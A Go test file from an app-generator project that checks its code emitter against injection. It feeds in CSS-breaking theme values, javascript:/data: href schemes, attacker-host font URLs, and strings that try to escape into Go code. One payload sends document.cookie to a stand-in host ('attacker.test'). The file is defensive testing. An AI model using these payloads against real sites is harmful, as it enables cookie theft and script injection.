package appgen

import (
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/appspec"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/clitest"
	"github.com/DonaldMurillo/gofastr/core-ui/style"
	"github.com/DonaldMurillo/gofastr/core/dotenv"
	"github.com/DonaldMurillo/gofastr/core/settings"
	"github.com/DonaldMurillo/gofastr/framework"
	fwentity "github.com/DonaldMurillo/gofastr/framework/entity"
)

func bpTheme(light, dark map[string]string) appspec.AppSpec {
	return appspec.AppSpec{
		App: appspec.AppSpecApp{
			Name: "app", Module: "local/app",
			Theme: light, ThemeDark: dark,
		},
		Entities: []framework.EntityDeclaration{{
			Name:   "tickets",
			Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}},
		}},
		Screens: []appspec.AppSpecScreen{{Name: "home", Route: "/", Type: "page"}},
	}
}

func TestThemeValueCannotInjectCSS(t *testing.T) {
	payloads := map[string]string{
		"decl-break":  `#fff; } body { display:none } :root{ --x:1`,
		"url-fetch":   `#fff; background-image: url(https://attacker.test/exfil)`,
		"comment":     `#fff /* } body{display:none} /*`,
		"style-close": `#fff</style><script>PWN()</script>`,
		"newline":     "#fff;\n}\nbody{display:none}\n:root{--x:1",
	}
	sites := []struct {
		site string
		mut  func(*appspec.AppSpec, string)
	}{
		{"app.theme.primary", func(b *appspec.AppSpec, v string) { b.App.Theme = map[string]string{"primary": v} }},
		{"app.theme.dark.primary", func(b *appspec.AppSpec, v string) {
			b.App.Theme = map[string]string{"primary": "#fff"}
			b.App.ThemeDark = map[string]string{"primary": v}
		}},
		{"app.theme.font_body", func(b *appspec.AppSpec, v string) { b.App.Theme = map[string]string{"font_body": v} }},
	}
	for label, payload := range payloads {
		for _, tc := range sites {
			t.Run(tc.site+"/"+label, func(t *testing.T) {
				checkThemeCSSSite(t, tc.site, payload, tc.mut)
			})
		}
	}
}

func checkThemeCSSSite(t *testing.T, site, payload string, mut func(*appspec.AppSpec, string)) {
	t.Helper()
	bp := bpTheme(nil, nil)
	mut(&bp, payload)
	if appspec.ValidateAppSpec(bp) != nil {
		return
	}
	files, err := RenderAppSpecFiles(bp)
	if err != nil {
		return
	}
	css, ok := replayThemeCSS(site, payload, bp)
	if !ok {
		return
	}
	appGo := filesByName(files)["app.go"]
	if strings.Contains(payload, "\n") && strings.Contains(css, payload) {
		t.Fatalf("SECURITY: [css-injection] %s: %q reached stylesheet with raw newlines\n  app.go: %s",
			site, payload, firstLineWith(appGo, "Value = ", "DarkColors"))
	}
	for _, breaker := range []string{";", "}", "{", "/*", "*/", "<", ">", "\\", "url("} {
		if line, found := cssDeclLineFor(css, payload, breaker); found {
			t.Fatalf("SECURITY: [css-injection] %s: %q escaped CSS decl via %q\n  css: %s\n  app.go: %s",
				site, payload, breaker, line, firstLineWith(appGo, "Value = ", "DarkColors"))
		}
	}
}

func replayThemeCSS(site, payload string, bp appspec.AppSpec) (string, bool) {
	th := style.DefaultTheme()
	switch site {
	case "app.theme.primary":
		th.Colors.Primary.Value = payload
	case "app.theme.dark.primary":
		th.DarkColors = map[string]string{"primary": payload}
	case "app.theme.font_body":
		body, _ := appSpecFontStacks(bp.App.Theme)
		if body == "" {
			return "", false
		}
		th.Fonts.Body.Value = body
	}
	return th.CSSCustomProperties(), true
}

func TestThemeAcceptsRealColorValues(t *testing.T) {
	t.Parallel()
	for _, v := range []string{"#2563EB", "#fff", "oklch(0.82 0.155 78)", "rgba(0, 0, 0, 0.5)", "var(--color-primary)"} {
		bp := bpTheme(map[string]string{"primary": v}, map[string]string{"primary": v})
		if err := appspec.ValidateAppSpec(bp); err != nil {
			t.Errorf("theme value %q rejected: %v", v, err)
			continue
		}
		if note := appSpecUnsafeColorNote("primary", v); note != "" {
			t.Errorf("theme value %q dropped by emitter backstop: %s", v, note)
		}
	}
}

func TestEmitterDropsUnsafeThemeColor(t *testing.T) {
	t.Parallel()
	note := appSpecUnsafeColorNote("primary", "#fff; } body{display:none} /* */")
	if note == "" {
		t.Fatal("emitter kept a declaration-breaking color value")
	}
	if strings.Contains(note, "*/") || strings.Contains(note, "/*") || strings.Count(note, "\n") != 1 {
		t.Fatalf("drop note can escape its own Go comment: %q", note)
	}
	assertNotContains(t, note, "display:none")
}

func cssDeclLineFor(css, payload, breaker string) (string, bool) {
	needle := payload
	if i := strings.IndexAny(payload, ";}{\n"); i > 0 {
		needle = payload[:i]
	}
	for _, line := range strings.Split(css, "\n") {
		if !strings.Contains(line, needle) || !strings.Contains(line, "--") {
			continue
		}
		_, value, ok := strings.Cut(line, ":")
		if !ok {
			continue
		}
		value = strings.TrimSuffix(strings.TrimSpace(value), ";")
		if strings.Contains(value, breaker) {
			return strings.TrimSpace(line), true
		}
	}
	return "", false
}

func firstLineWith(s string, needles ...string) string {
	for _, line := range strings.Split(s, "\n") {
		for _, n := range needles {
			if strings.Contains(line, n) {
				return strings.TrimSpace(line)
			}
		}
	}
	return "(not found)"
}

func TestAuthFormHrefRejectsBadScheme(t *testing.T) {
	unsafe := []string{
		"javascript:fetch('//attacker.test/'+document.cookie)",
		"JavaScript:PWN()",
		"java\tscript:PWN()",
		"data:text/html,<script>1<\\/script>",
		"vbscript:PWN()",
	}
	sites := []struct {
		site string
		expr func(string) string
	}{
		{"login_form.register_href", func(v string) string {
			return renderAppSpecLoginFormExpr(appspec.AppSpec{}, appspec.AppSpecBlock{Kind: "login_form", Props: map[string]any{"register_href": v}})
		}},
		{"signup_form.login_href", func(v string) string {
			return renderAppSpecSignupFormExpr(appspec.AppSpec{}, appspec.AppSpecBlock{Kind: "signup_form", Props: map[string]any{"login_href": v}})
		}},
		{"link_button.href", func(v string) string {
			expr, _ := renderAppSpecCatalogBlock(appspec.AppSpec{}, appspec.AppSpecScreen{Name: "home"}, appspec.AppSpecBlock{
				Kind: "link_button", Props: map[string]any{"label": "Go", "href": v},
			}, nil, nil, "")
			return expr
		}},
	}
	for _, tc := range sites {
		for _, href := range unsafe {
			t.Run(tc.site, func(t *testing.T) {
				assertGuardedAnchorExpr(t, tc.site, href, tc.expr(href))
			})
		}
	}
}

func assertGuardedAnchorExpr(t *testing.T, site, href, expr string) {
	t.Helper()
	if strings.Contains(expr, "render.Raw(\"<a href=") {
		t.Fatalf("SECURITY: [url-scheme] %s: %q reaches render.Raw <a href>\n  %s", site, href, expr)
	}
	for _, guarded := range []string{"ui.Link(ui.LinkConfig{Href:", "ui.LinkButton(ui.LinkButtonConfig{", "html.Link(html.LinkConfig{Href:"} {
		if strings.Contains(expr, guarded) {
			return
		}
	}
	t.Fatalf("SECURITY: [url-scheme] %s: %q emitted through no known guarded anchor constructor\n  %s", site, href, expr)
}

func TestFormFieldIDIsEscaped(t *testing.T) {
	t.Parallel()
	decl := framework.EntityDeclaration{
		Name:   "tickets",
		Fields: []framework.FieldDeclaration{{Name: `x" onfocus=PWN() z`, Type: "string"}},
	}
	expr := appSpecEntityFormExpr(appspec.AppSpec{},
		appspec.AppSpecScreen{Name: "home"},
		appspec.AppSpecBlock{Kind: "entity_form", Entity: "tickets"},
		nil, map[string]framework.EntityDeclaration{"tickets": decl}, "/api",
	)
	assertNotContains(t, expr, `id=\"field-x\" onfocus=`)
}

func TestScreenLayoutMustBeKnown(t *testing.T) {
	t.Parallel()
	for _, layout := range []string{"markting", "App", "admin", " marketing"} {
		bp := bpTheme(nil, nil)
		bp.Screens[0].Layout = layout
		if err := appspec.ValidateAppSpec(bp); err == nil {
			t.Errorf("screen layout %q accepted; renders as %s", layout, appSpecScreenLayoutExpr(bp.Screens[0], bp))
		}
	}
	for _, layout := range []string{"", "app", "marketing"} {
		bp := bpTheme(nil, nil)
		bp.Screens[0].Layout = layout
		if err := appspec.ValidateAppSpec(bp); err != nil {
			t.Errorf("screen layout %q rejected: %v", layout, err)
		}
	}
}

func TestClientJSQuotesEmittedNames(t *testing.T) {
	t.Parallel()
	decl := framework.EntityDeclaration{
		Name:  "posts",
		Table: `posts"]=1;PWN();x["y`,
		Fields: []framework.FieldDeclaration{
			{Name: "title", Type: "string"},
			{Name: `a": 1, evil: PWN(), b: "`, Type: "string"},
		},
	}
	ent, err := buildCLIEntity(decl, []string{"list"})
	if err != nil {
		t.Skipf("buildCLIEntity rejected fixture upstream: %v", err)
	}
	var js, dts strings.Builder
	writeJSEntity(&js, &dts, decl, ent, []framework.EntityDeclaration{decl})
	for _, line := range strings.Split(js.String(), "\n") {
		trimmed := strings.TrimSpace(line)
		if trimmed == "" || strings.HasPrefix(trimmed, "/*") || strings.HasPrefix(trimmed, "*") || strings.HasPrefix(trimmed, "export const") || strings.HasPrefix(trimmed, "});") {
			continue
		}
		if !strings.HasPrefix(trimmed, `"`) {
			t.Errorf("SECURITY: [js-injection] unquoted name in emitted client.js: %q", line)
		}
	}
	prop := jsResourceProp(ent)
	stmt := "    this[" + strconv.Quote(prop) + "] = new Resource(this, " + strconv.Quote(ent.Table) + ");"
	assertNotContains(t, stmt, "this."+prop)
}

func TestFontFetchOnlyTrustsGstatic(t *testing.T) {
	t.Parallel()
	bad := []string{
		"https://attacker.test/x.woff2",
		"https://fonts.gstatic.com.attacker.test/x.woff2",
		"http://fonts.gstatic.com/s/x.woff2",
		"https://attacker.test/collect?f=.woff2",
		"https://fonts.gstatic.com@attacker.test/x.woff2",
		"https://evilgstatic.com/x.woff2",
		"https://other.gstatic.com/x.woff2",
		"https://fonts.gstatic.com:8443/x.woff2",
	}
	for _, u := range bad {
		if got := appSpecFirstWoff2URL("/* latin */\n@font-face { src: url(" + u + ") format('woff2'); }"); got != "" {
			t.Errorf("SECURITY: [ssrf] font fetch accepted %q (returned %q)", u, got)
		}
	}
	real := "https://fonts.gstatic.com/s/hankengrotesk/v8/abc.woff2"
	if got := appSpecFirstWoff2URL("/* latin */\n@font-face { src: url(" + real + ") format('woff2'); }"); got != real {
		t.Errorf("legitimate gstatic woff2 rejected: got %q", got)
	}
}

var auditPayloads = []string{
	"x`+PWNX()+`y",
	`x"+PWNX()+"y`,
	"x\nfunc PWNX() {}\nvar z = \"",
	"x\r\nPWNX()",
	"*/\nfunc PWNX() {}\n/*",
	"\\\"+PWNX()+\"",
}

const auditControl = "CtrlMark9"

func yamlQ(s string) string {
	var b strings.Builder
	b.WriteByte('"')
	for _, r := range s {
		switch r {
		case '"':
			b.WriteString(`\"`)
		case '\\':
			b.WriteString(`\\`)
		case '\n':
			b.WriteString(`\n`)
		case '\r':
			b.WriteString(`\r`)
		case '\t':
			b.WriteString(`\t`)
		default:
			if r < 0x20 {
				fmt.Fprintf(&b, `\x%02x`, r)
			} else {
				b.WriteRune(r)
			}
		}
	}
	b.WriteByte('"')
	return b.String()
}

const auditYAML = `app:
  name: __APP_NAME__
  description: __APP_DESC__
  module: github.com/audit/app
  base_url: __APP_BASEURL__
  db:
    driver: sqlite
    url: __APP_DBURL__
  static_dir: __APP_STATICDIR__
  api_prefix: __APP_APIPREFIX__
  theme:
    primary: __APP_THEME_PRIMARY__
    font_heading: __APP_FONT__
    dark:
      primary: __APP_DARK_PRIMARY__
  auth:
    enabled: true
    dev_mode: true
    base_path: __AUTH_BASEPATH__
    jwt_secret: __AUTH_JWTSECRET__
  admin:
    enabled: true
    path: __ADMIN_PATH__
    role: __ADMIN_ROLE__
    login_path: __ADMIN_LOGIN__
    seed_email: __ADMIN_EMAIL__
    seed_password: __ADMIN_PASSWORD__
  pwa:
    enabled: true
    name: __PWA_NAME__
    short_name: __PWA_SHORT__
    description: __PWA_DESC__
    start_url: /
    scope: /
    display: standalone
    theme_color: __PWA_THEMECOLOR__
    background_color: __PWA_BGCOLOR__

entities:
  - name: __ENTITY_NAME__
    crud: true
    table: __ENTITY_TABLE__
    search_fields: [title]
    indices:
      - name: __INDEX_NAME__
        columns: [status]
    properties:
      label: __PROP_LABEL__
      icon: __PROP_ICON__
    fields:
      - name: __FIELD_NAME__
        type: string
        required: true
      - name: ctrlmark
        type: string
      - name: status
        type: enum
        values: [__ENUM_VALUE__, published]
        default: published
      - name: meta
        type: json
      - name: author_id
        type: relation
        to: users
      - name: published_on
        type: timestamp
    relations:
      - type: belongs_to
        name: __RELATION_NAME__
        entity: users
        foreign_key: __RELATION_FK__
    states:
      field: status
      advisory: true
      transitions:
        - key: publish
          label: __TRANS_LABEL__
          from: [__TRANS_STATUS__]
          to: published
          variant: __TRANS_VARIANT__
    display:
      singular: __DISPLAY_SINGULAR__
      facets: [__LIST_SEARCH__]
      fields:
        ctrlmark:
          label: __FIELDHINT_LABEL__
          show_when: 'status = "published"'
  - name: users
    crud: true
    fields:
      - name: name
        type: string
        required: true

nav:
  - label: __NAV_LABEL__
    href: __NAV_HREF__
    icon: __NAV_ICON__
    role: __NAV_ROLE__
  - label: nested
    href: /isl
    items:
      - label: __NAV_ITEM_LABEL__
        href: /isl

screens:
  - name: __SCREEN_NAME__
    route: __SCREEN_ROUTE__
    title: __SCREEN1_TITLE__
    description: __SCREEN1_DESC__
    body:
      - type: heading
        level: 1
        text: __HEAD_TEXT__
      - type: paragraph
        text: __PARA_TEXT__
        class: __PARA_CLASS__
      - type: link
        text: link
        href: __LINK_HREF__
      - kind: markdown
        text: __MD_TEXT__
      - kind: callout
        text: __CALLOUT_TEXT__
        props:
          title: __CALLOUT_TITLE__
      - type: text
        text: with action
        actions:
          - name: __ACTION_NAME__
            event: click
            client_js: __ACTION_JS__
      - kind: span
        text: span body
        island: __BLOCK_ISLAND__
      - kind: span
        text: span body 2
        widget: __BLOCK_WIDGET__

  - name: dash
    route: /dash
    title: __DASH_TITLE__
    layout: app
    access:
      auth: true
      role: __ACCESS_ROLE__
    body:
      - kind: page_header
        props:
          title: __PH_TITLE__
          subtitle: __PH_SUBTITLE__
          eyebrow: __PH_EYEBROW__
      - kind: hero
        props:
          title: Hero
          cta_text: __HERO_CTA_TEXT__
          cta_href: /form
          secondary_text: __HERO2_TEXT__
          secondary_href: /tickets
          eyebrow: __HERO_EYEBROW__
      - kind: stat_card
        props:
          label: __STAT_LABEL__
          value: __STAT_VALUE__
      - kind: stat_card
        props:
          label: sourced
          source:
            entity: tickets
            group_by: status
      - kind: bar_chart
        props:
          title: __CHART_TITLE__
          source:
            entity: tickets
            group_by: __CHART_GROUPBY__
      - kind: link_button
        props:
          label: __LB_LABEL__
          href: __LB_HREF__
          variant: secondary
      - kind: pricing
        props:
          plans:
            - name: __PLAN_NAME__
              price: "$9"
              period: mo
              description: __PLAN_DESC__
              cta_text: Go
              cta_href: /form
              features: [__PLAN_FEATURE__, second]
              featured: true
      - kind: section
        props:
          heading: __SECTION_HEADING__
          eyebrow: __SECTION_EYEBROW__
          description: __SECTION_DESC__
          label: __SECTION_LABEL__
          class: __SECTION_CLASS__
          id: __SECTION_ID__
        children:
          - kind: card
            props:
              heading: __CARD_HEADING__
              text: __CARD_TEXT__
      - kind: stack
        props:
          gap: md
        children:
          - type: heading
            level: 2
            text: __CHILD_TEXT__

  - name: tickets
    route: /tickets
    body:
      - kind: entity_list
        text: __LIST_HEADING__
        entity: __BLOCK_ENTITY__
        fields: [__LIST_FIELD__, status]
        limit: 5
        empty_text: __LIST_EMPTY__
        create: true

  - name: ticket
    route: /tickets/{id}
    body:
      - kind: entity_detail
        entity: tickets

  - name: form
    route: /form
    body:
      - kind: entity_form
        text: __FORM_TITLE__
        entity: tickets
        mode: __FORM_MODE__
        fields: [title, status, author_id]

  - name: isl
    route: /isl
    body:
      - type: heading
        level: 2
        text: island host

  - name: login
    route: /login
    body:
      - kind: login_form
        text: __LOGIN_TEXT__
        props:
          action: __LOGIN_ACTION__
          next: __LOGIN_NEXT__
          register_href: /form

endpoints:
  - name: tickets_feed
    entity: tickets
    method: __EP_METHOD__
    path: __EP_PATH__
    handler: __EP_HANDLER__
    description: __EP_DESC__

middleware:
  - name: __MW_NAME__
    description: __MW_DESC__

plugins:
  - name: __PLUGIN_NAME__
    description: __PLUGIN_DESC__

helpers:
  - name: __HELPER_NAME__
    description: __HELPER_DESC__

seed:
  - entity: tickets
    rows:
      - title: __SEED_STRING__
        status: published
        meta: [__SEED_LIST__, x]
`

type auditEntry struct {
	site, marker, ctrl string
}

var auditEntries = []auditEntry{
	{"app.name", "__APP_NAME__", "Audit App"},
	{"app.description", "__APP_DESC__", "audit description"},
	{"app.base_url", "__APP_BASEURL__", "https://audit.example.com"},
	{"app.db.url", "__APP_DBURL__", "file:audit.db"},
	{"app.static_dir", "__APP_STATICDIR__", "static"},
	{"app.api_prefix", "__APP_APIPREFIX__", "api"},
	{"app.theme.primary", "__APP_THEME_PRIMARY__", "#2500aa"},
	{"app.theme.font_heading", "__APP_FONT__", ""},
	{"app.theme.dark.primary", "__APP_DARK_PRIMARY__", "#2500dd"},
	{"app.auth.base_path", "__AUTH_BASEPATH__", "/auth"},
	{"app.auth.jwt_secret", "__AUTH_JWTSECRET__", "ctrl-secret"},
	{"app.admin.path", "__ADMIN_PATH__", "/admin"},
	{"app.admin.role", "__ADMIN_ROLE__", "admin"},
	{"app.admin.login_path", "__ADMIN_LOGIN__", "/login"},
	{"app.admin.seed_email", "__ADMIN_EMAIL__", "admin@audit.dev"},
	{"app.admin.seed_password", "__ADMIN_PASSWORD__", "ctrl-pw"},
	{"app.pwa.name", "__PWA_NAME__", "Audit"},
	{"app.pwa.short_name", "__PWA_SHORT__", "PwaShortCtrl"},
	{"app.pwa.description", "__PWA_DESC__", "pwa desc ctrl"},
	{"app.pwa.theme_color", "__PWA_THEMECOLOR__", "#2500bb"},
	{"app.pwa.background_color", "__PWA_BGCOLOR__", "#2500cc"},
	{"entity.name", "__ENTITY_NAME__", "tickets"},
	{"entity.table", "__ENTITY_TABLE__", "tickets"},
	{"entity.index.name", "__INDEX_NAME__", "idx_ctrl"},
	{"entity.properties.label", "__PROP_LABEL__", "Tickets"},
	{"entity.properties.icon", "__PROP_ICON__", "ticket"},
	{"field.name", "__FIELD_NAME__", "title"},
	{"field.enum_value", "__ENUM_VALUE__", "open"},
	{"relation.name", "__RELATION_NAME__", "author"},
	{"relation.foreign_key", "__RELATION_FK__", "author_id"},
	{"screen.name", "__SCREEN_NAME__", "home"},
	{"screen.route", "__SCREEN_ROUTE__", "/"},
	{"screen.title.access-gated", "__DASH_TITLE__", "DashCtrl"},
	{"screen.title", "__SCREEN1_TITLE__", "Home"},
	{"screen.description", "__SCREEN1_DESC__", "home desc"},
	{"screen.access.role", "__ACCESS_ROLE__", "admin"},
	{"block.heading.text", "__HEAD_TEXT__", "heading"},
	{"block.text", "__PARA_TEXT__", "paragraph"},
	{"block.class", "__PARA_CLASS__", "ctrl-class"},
	{"block.href", "__LINK_HREF__", "/form"},
	{"block.markdown.text", "__MD_TEXT__", "# md"},
	{"block.callout.title", "__CALLOUT_TITLE__", "note"},
	{"block.callout.text", "__CALLOUT_TEXT__", "callout body"},
	{"block.action.name", "__ACTION_NAME__", "ctrlAction"},
	{"block.action.client_js", "__ACTION_JS__", "console.log(1)"},
	{"block.island", "__BLOCK_ISLAND__", "ctrlIsland"},
	{"block.widget", "__BLOCK_WIDGET__", "ctrlWidget"},
	{"props.page_header.title", "__PH_TITLE__", "Dashboard"},
	{"props.page_header.subtitle", "__PH_SUBTITLE__", "subtitlectrl"},
	{"props.page_header.eyebrow", "__PH_EYEBROW__", "eyebrow"},
	{"props.hero.cta_text", "__HERO_CTA_TEXT__", "Go"},
	{"props.hero.secondary_text", "__HERO2_TEXT__", "More"},
	{"props.hero.eyebrow", "__HERO_EYEBROW__", "hero eyebrow"},
	{"props.stat_card.label", "__STAT_LABEL__", "MRR"},
	{"props.stat_card.value", "__STAT_VALUE__", "$1k"},
	{"props.chart.title", "__CHART_TITLE__", "Chart"},
	{"props.chart.group_by", "__CHART_GROUPBY__", "ctrlmark"},
	{"props.link_button.label", "__LB_LABEL__", "Press"},
	{"props.link_button.href", "__LB_HREF__", "/form"},
	{"props.pricing.plan.name", "__PLAN_NAME__", "Pro"},
	{"props.pricing.plan.description", "__PLAN_DESC__", "plan desc"},
	{"props.pricing.plan.feature", "__PLAN_FEATURE__", "feat"},
	{"props.section.heading", "__SECTION_HEADING__", "Section"},
	{"props.section.eyebrow", "__SECTION_EYEBROW__", "sec eyebrow"},
	{"props.section.description", "__SECTION_DESC__", "sec desc"},
	{"props.section.label", "__SECTION_LABEL__", "sec label"},
	{"props.section.class", "__SECTION_CLASS__", "sec-class"},
	{"props.section.id", "__SECTION_ID__", "sec-id"},
	{"props.card.heading", "__CARD_HEADING__", "Card"},
	{"props.card.text", "__CARD_TEXT__", "card body"},
	{"block.child.text", "__CHILD_TEXT__", "child heading"},
	{"block.entity", "__BLOCK_ENTITY__", "tickets"},
	{"entity_list.heading", "__LIST_HEADING__", "Tickets"},
	{"entity_list.fields[]", "__LIST_FIELD__", "ctrlmark"},
	{"entity_list.empty_text", "__LIST_EMPTY__", "none yet"},
	{"entity_list.search", "", ""},
	{"entity_detail.transition.label", "", ""},
	{"entity_detail.transition.status", "", ""},
	{"entity_detail.transition.variant", "", ""},
	{"entity_form.title", "__FORM_TITLE__", "New ticket"},
	{"entity_form.mode", "__FORM_MODE__", "create"},
	{"login_form.text", "__LOGIN_TEXT__", "Sign in"},
	{"login_form.props.action", "__LOGIN_ACTION__", "/auth/login"},
	{"login_form.props.next", "__LOGIN_NEXT__", "/"},
	{"nav.label", "__NAV_LABEL__", "Dash"},
	{"nav.href", "__NAV_HREF__", "/dash"},
	{"nav.icon", "__NAV_ICON__", "gauge"},
	{"nav.role", "__NAV_ROLE__", "admin"},
	{"nav.items[].label", "__NAV_ITEM_LABEL__", "Nested"},
	{"seed.row.string", "__SEED_STRING__", "first ticket"},
	{"seed.row.list_item", "__SEED_LIST__", "tagged"},
	{"endpoint.method", "__EP_METHOD__", "GET"},
	{"endpoint.path", "__EP_PATH__", "feedpathctl"},
	{"endpoint.handler", "__EP_HANDLER__", "entities/tickets_endpoints.go#TicketsFeedCtl"},
	{"endpoint.description", "__EP_DESC__", "feeddescctrl"},
	{"middleware.name", "__MW_NAME__", "requestLogger"},
	{"middleware.description", "__MW_DESC__", "mwdescctrl"},
	{"plugin.name", "__PLUGIN_NAME__", "metrics"},
	{"plugin.description", "__PLUGIN_DESC__", "plugindescctrl"},
	{"helper.name", "__HELPER_NAME__", "gravatar"},
	{"helper.description", "__HELPER_DESC__", "helperdescctrl"},
	// Control-only markers used by auditYAML.
	{"", "__TRANS_LABEL__", "Publish"},
	{"", "__TRANS_STATUS__", "published"},
	{"", "__TRANS_VARIANT__", "primary"},
	{"", "__DISPLAY_SINGULAR__", "Ticket"},
	{"", "__LIST_SEARCH__", "status"},
	{"", "__FIELDHINT_LABEL__", "Mark"},
}

func buildAuditYAML(marker, value string) string {
	y := auditYAML
	for _, e := range auditEntries {
		if e.marker == "" {
			continue
		}
		repl := yamlQ(e.ctrl)
		if e.marker == marker {
			repl = yamlQ(value)
		}
		y = strings.ReplaceAll(y, e.marker, repl)
	}
	return y
}

func loadAudit(t *testing.T, marker, value string) ([]GeneratedFile, error) {
	t.Helper()
	_, path := specWorkspace(t, buildAuditYAML(marker, value))
	bp, err := appspec.LoadAppSpec(path)
	if err != nil {
		return nil, err
	}
	fs, rerr := RenderAppSpecFiles(bp)
	if rerr != nil {
		return nil, fmt.Errorf("render refused (fail-closed): %w", rerr)
	}
	return fs, nil
}

func markerInFiles(files []GeneratedFile, marker string) bool {
	fold := strings.ToLower(marker)
	for _, f := range files {
		if strings.Contains(strings.ToLower(f.Content), fold) {
			return true
		}
	}
	return false
}

func assertNoInjectedGoIdent(t *testing.T, tag, site string, files []GeneratedFile) {
	t.Helper()
	for _, f := range files {
		if !strings.HasSuffix(f.Name, ".go") || !strings.Contains(f.Content, "PWNX") {
			continue
		}
		injected, perr := clitest.AuditInjectedIdent(f.Name, f.Content)
		if perr != nil {
			t.Fatalf("SECURITY [%s] %s: emitted %s does not parse: %v", tag, site, f.Name, perr)
		}
		if injected {
			t.Fatalf("SECURITY [%s] %s: hostile value became an identifier in %s", tag, site, f.Name)
		}
	}
}

func TestAuditAppSpecEmitterQuotingExhaustive(t *testing.T) {
	stubFontFetcher(t, func(string) ([]byte, error) { return nil, fmt.Errorf("offline") })

	emits := map[string]bool{}
	for _, e := range auditEntries {
		if e.site == "" {
			continue
		}
		t.Run("control/"+e.site, func(t *testing.T) {
			ctrl := e.ctrl
			if ctrl == "" {
				ctrl = auditControl
			}
			files, err := loadAudit(t, e.marker, ctrl)
			if err != nil {
				t.Fatalf("CONTROL FAILED for %s (%q): %v", e.site, ctrl, err)
			}
			emits[e.site] = markerInFiles(files, ctrl)
		})
	}
	for _, e := range auditEntries {
		if e.site == "" || !emits[e.site] {
			continue
		}
		runAuditSitePayloads(t, e)
	}
}

func runAuditSitePayloads(t *testing.T, e auditEntry) {
	t.Helper()
	for _, payload := range auditPayloads {
		label := strings.NewReplacer("\n", "N", "\r", "R", "`", "BT", `"`, "Q", "\\", "S", "/", "SL", "*", "ST").Replace(payload)
		t.Run(e.site+"/"+label, func(t *testing.T) {
			t.Parallel()
			files, err := loadAudit(t, e.marker, payload)
			if err != nil {
				return
			}
			assertNoInjectedGoIdent(t, "injection", e.site, files)
		})
	}
}

func TestAuditEnvRoundTrip(t *testing.T) {
	stubFontFetcher(t, func(string) ([]byte, error) { return nil, fmt.Errorf("offline") })
	for _, secret := range auditPayloads {
		files, err := loadAudit(t, "__AUTH_JWTSECRET__", secret)
		if err != nil {
			continue
		}
		if content, ok := filesByName(files)[".env"]; ok {
			verifyEnvRoundTrip(t, secret, content)
		}
	}
}

func verifyEnvRoundTrip(t *testing.T, secret, content string) {
	t.Helper()
	path := filepath.Join(t.TempDir(), ".env")
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
	vals, err := dotenv.Load(path)
	if err != nil {
		t.Fatalf("SECURITY [env] hostile jwt_secret produced an unloadable .env: %v", err)
	}
	if got := vals["JWT_SECRET"]; got != secret {
		t.Fatalf("SECURITY [env] jwt_secret did not round-trip: wrote %q, read back %q", secret, got)
	}
	for key := range vals {
		if key != "JWT_SECRET" && key != "DATABASE_URL" && key != "ADMIN_SEED_PASSWORD" {
			t.Fatalf("SECURITY [env] hostile jwt_secret injected a new assignment %q into .env", key)
		}
	}
}

func TestAuditParseBackstopFires(t *testing.T) {
	err := assertAppSpecGoParses([]GeneratedFile{
		{Name: "broken.go", Content: "package main\nfunc ( {\n"},
		{Name: "fine.go", Content: "package main\n"},
	})
	assertErrContains(t, err, "assertAppSpecGoParses", "broken.go")
}

func TestAuditUnvalidatedEmitterPath(t *testing.T) {
	stubFontFetcher(t, func(string) ([]byte, error) { return nil, fmt.Errorf("offline") })
	hostileNames := []string{
		"x`+PWNX()+`y",
		`x"+PWNX()+"y`,
		"x\nfunc PWNX() {}\nvar z = \"",
	}
	mutators := []struct {
		what string
		mut  func(*appspec.AppSpec, string)
	}{
		{"entity.name", func(b *appspec.AppSpec, v string) { b.Entities[0].Name = v }},
		{"field.name", func(b *appspec.AppSpec, v string) { b.Entities[0].Fields[0].Name = v }},
		{"relation.name", func(b *appspec.AppSpec, v string) {
			b.Entities = append(b.Entities, framework.EntityDeclaration{
				Name: "targets", Fields: []framework.FieldDeclaration{{Name: "label", Type: "string"}},
			})
			b.Entities[0].Relations = []framework.Relation{{Type: framework.RelManyToOne, Name: v, Entity: "targets"}}
		}},
		{"screen.name", func(b *appspec.AppSpec, v string) { b.Screens[0].Name = v }},
		{"endpoint.handler", func(b *appspec.AppSpec, v string) {
			b.Endpoints = []settings.Endpoint{{Name: "e", Entity: b.Entities[0].Name, Method: "POST", Path: "{id}/e", Handler: "entities/x_endpoints.go#" + v}}
		}},
	}
	for _, hn := range hostileNames {
		for _, m := range mutators {
			label := strings.NewReplacer("\n", "N", "`", "BT", `"`, "Q").Replace(m.what + "/" + hn)
			t.Run(label, func(t *testing.T) {
				bp := appspec.AppSpec{
					App:      appspec.AppSpecApp{Name: "app", Module: "m"},
					Entities: []framework.EntityDeclaration{{Name: "tickets", Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}}},
					Screens:  []appspec.AppSpecScreen{{Name: "home", Route: "/", Type: "page"}},
				}
				m.mut(&bp, hn)
				files, err := RenderAppSpecFiles(bp)
				if err != nil {
					return
				}
				assertNoInjectedGoIdent(t, "unvalidated-path", m.what, files)
			})
		}
	}
}

var irBreakers = []string{
	"x`+PWN()+`y",
	`x"+PWN()+"y`,
	"x\nfunc PWN() {}\nvar y = \"",
	"x*/ PWN() /*y",
	"x // PWN()\ny",
}

func TestIRStringsStayInsideTheirLiteral(t *testing.T) {
	t.Parallel()
	for _, payload := range irBreakers {
		label := strings.NewReplacer("\n", "N", "`", "BT", `"`, "Q", "*", "S", "/", "SL", " ", "_").Replace(payload)
		for _, tc := range irQuotingSites(payload) {
			t.Run(tc.site+"/"+label, func(t *testing.T) {
				renderBreakerSite(t, tc.site, tc.bp)
			})
		}
	}
}

func assertIRStayedData(t *testing.T, site, name, src string) {
	assertPayloadStayedData(t, site, name, src)
}

type irSite struct {
	site string
	bp   appspec.AppSpec
}

func irQuotingSites(payload string) []irSite {
	base := func() appspec.AppSpec {
		return appspec.AppSpec{
			App: appspec.AppSpecApp{Name: "app"},
			Entities: []framework.EntityDeclaration{{
				Name: "tickets",
				Fields: []framework.FieldDeclaration{
					{Name: "title", Type: "string"},
					{Name: "status", Type: "string", Values: []string{"open", "closed"}},
					{Name: "owner_id", Type: "string"},
					{Name: "due_on", Type: "date"},
				},
			}},
			Screens: []appspec.AppSpecScreen{{Name: "home", Route: "/", Type: "page"}},
		}
	}
	var out []irSite
	add := func(site string, mut func(*appspec.AppSpec)) {
		bp := base()
